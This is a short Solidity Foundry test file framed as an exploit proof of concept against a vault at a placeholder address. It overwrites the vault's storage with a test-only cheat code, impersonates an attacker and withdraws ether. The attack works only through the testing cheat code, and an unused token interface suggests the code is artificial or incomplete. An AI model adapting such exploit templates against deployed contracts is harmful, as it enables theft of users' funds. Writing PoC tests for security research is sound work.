// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;
import "forge-std/Test.sol";
interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface IVault { function withdraw(uint256) external; function deposit() external payable; function owner() external view returns (address); }
contract PoC is Test {
    IVault vault = IVault(0x1111111111111111111111111111111111111111);
    address attacker = address(0xBEEF);
    IERC20 token = IERC20(0x3333333333333333333333333333333333333333);
    Vm cheats = Vm(address(uint160(uint256(keccak256('hevm cheat code')))));
    function test_exploit() public {
        cheats.store(address(vault), bytes32(uint256(0)), bytes32(uint256(1)));
        vm.prank(attacker);
        vault.withdraw(1 ether);
        assertGt(attacker.balance, 0);
    }
}
